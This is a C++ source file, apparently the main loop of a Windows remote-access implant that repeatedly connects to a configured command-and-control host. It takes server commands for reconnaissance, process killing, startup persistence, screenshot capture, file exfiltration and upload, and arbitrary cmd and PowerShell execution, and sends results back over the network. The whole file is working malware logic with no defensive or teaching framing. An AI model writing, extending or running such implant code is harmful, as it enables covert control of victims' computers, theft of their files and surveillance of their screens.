#include "config.h"
#include "network.h"
#include "auth.h"
#include "shell.h"
#include "sysinfo.h"
#include "process.h"
#include "recon.h"
#include "screenshot.h"
#include "file_transfer.h"
#include "persist.h"
#include "logger.h"
#include <windows.h>
#include <string>
#include <iostream>
#include <thread>
#include <chrono>
#include <sstream>

static std::string gen_id() {
    char buf[16]{};
    sprintf_s(buf, "%08x", GetTickCount());
    return buf;
}

static std::string json_escape(const std::string& s) {
    std::string o;
    o.reserve(s.size() + 16);
    for (unsigned char c : s) {
        switch (c) {
        case '\\': o += "\\\\"; break;
        case '"':  o += "\\\""; break;
        case '\n': o += "\\n"; break;
        case '\r': o += "\\r"; break;
        case '\t': o += "\\t"; break;
        default:
            if (c < 0x20) { char b[8]; sprintf_s(b, "\\u%04x", c); o += b; }
            else o += static_cast<char>(c);
        }
    }
    return o;
}

static std::string extract_str(const std::string& frame, const std::string& key) {
    auto k = frame.find("\"" + key + "\"");
    if (k == std::string::npos) return {};
    auto c = frame.find(':', k);
    if (c == std::string::npos) return {};
    auto q1 = frame.find('"', c);
    if (q1 == std::string::npos) return {};
    auto q2 = frame.find('"', q1 + 1);
    if (q2 == std::string::npos) return {};
    return frame.substr(q1 + 1, q2 - q1 - 1);
}

int main(int argc, char** argv) {
    AgentConfig cfg;
    std::string cfgpath = resolve_config_path();
    load_config(cfgpath, cfg);
    bool debug = false;
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        if (a == "--host" && i + 1 < argc) cfg.host = argv[++i];
        else if (a == "--port" && i + 1 < argc) cfg.port = atoi(argv[++i]);
        else if (a == "--token" && i + 1 < argc) cfg.secret = argv[++i];
        else if (a == "--console") { AllocConsole(); debug = true; }
    }
    std::string agent_id = gen_id();
    Network net;
    int delay = cfg.reconnect_initial;
    while (true) {
        if (net.connect(cfg.host, cfg.port)) {
            if (do_auth(net, cfg.secret, agent_id, cfg.host)) {
                delay = cfg.reconnect_initial;
                log_line("authenticated " + agent_id);
                if (debug) std::cout << "[+] authenticated " << agent_id << std::endl;
                while (net.connected()) {
                    std::string frame;
                    if (!net.recv_frame(frame)) break;
                    if (debug) std::cout << "[<] " << frame.substr(0, 120) << std::endl;

                    if (frame.find("\"ping\"") != std::string::npos) {
                        net.send_frame("{\"type\":\"pong\"}");
                        continue;
                    }

                    std::string mode = extract_str(frame, "mode");
                    std::string cmd  = extract_str(frame, "cmd");
                    if (mode.empty()) {
                        if (cmd == "sysinfo" || cmd == "pslist" || cmd == "recon" || cmd == "screenshot" || cmd == "persist")
                            mode = cmd;
                        else if (!cmd.empty())
                            mode = "cmd";
                    }

                    std::string out;
                    if (mode == "sysinfo") {
                        out = get_sysinfo();
                    } else if (mode == "pslist") {
                        out = list_processes();
                    } else if (mode == "recon") {
                        out = recon();
                    } else if (mode == "kill") {
                        unsigned long pid = std::strtoul(cmd.c_str(), nullptr, 10);
                        out = kill_pid(pid) ? "killed" : "kill failed";
                    } else if (mode == "persist") {
                        out = install_startup_bat("@echo off\nstart \"\" \"%~0\"") ? "persist ok" : "persist failed";
                    } else if (mode == "screenshot") {
                        auto b64 = capture_screenshot_b64();
                        std::string resp = "{\"type\":\"result\",\"file_b64\":\"" + b64 + "\",\"filename\":\"shot_" + agent_id + ".bmp\",\"output\":\"screenshot\"}";
                        net.send_frame(resp);
                        continue;
                    } else if (mode == "download") {
                        auto b64 = download_file_b64(cmd);
                        if (b64.empty()) out = "download failed";
                        else {
                            std::string fname = cmd;
                            auto slash = fname.find_last_of("\\/");
                            if (slash != std::string::npos) fname = fname.substr(slash + 1);
                            std::string resp = "{\"type\":\"result\",\"file_b64\":\"" + b64 + "\",\"filename\":\"" + fname + "\",\"output\":\"download\"}";
                            net.send_frame(resp);
                            continue;
                        }
                    } else if (mode == "upload") {
                        auto chunk = extract_str(frame, "chunk_b64");
                        auto fname = extract_str(frame, "filename");
                        bool ok = upload_chunk(fname.empty() ? cmd : fname, chunk, false);
                        out = ok ? "upload ok" : "upload failed";
                    } else if (mode == "ps") {
                        out = run_ps(cmd);
                    } else if (mode == "cmd" || mode == "exec") {
                        if (cmd.rfind("cmd ", 0) == 0) cmd = cmd.substr(4);
                        if (cmd.rfind("ps ", 0) == 0) { out = run_ps(cmd.substr(3)); }
                        else out = run_cmd(cmd.empty() ? "whoami" : cmd);
                    } else {
                        out = "unknown mode: " + mode;
                    }

                    std::string resp = "{\"type\":\"result\",\"output\":\"" + json_escape(out) + "\"}";
                    net.send_frame(resp);
                    if (debug) std::cout << "[>] result " << out.size() << " bytes" << std::endl;
                }
            }
            net.disconnect();
        }
        std::this_thread::sleep_for(std::chrono::seconds(delay));
        delay = std::min(static_cast<int>(delay * cfg.reconnect_mult), cfg.reconnect_max);
    }
    return 0;
}
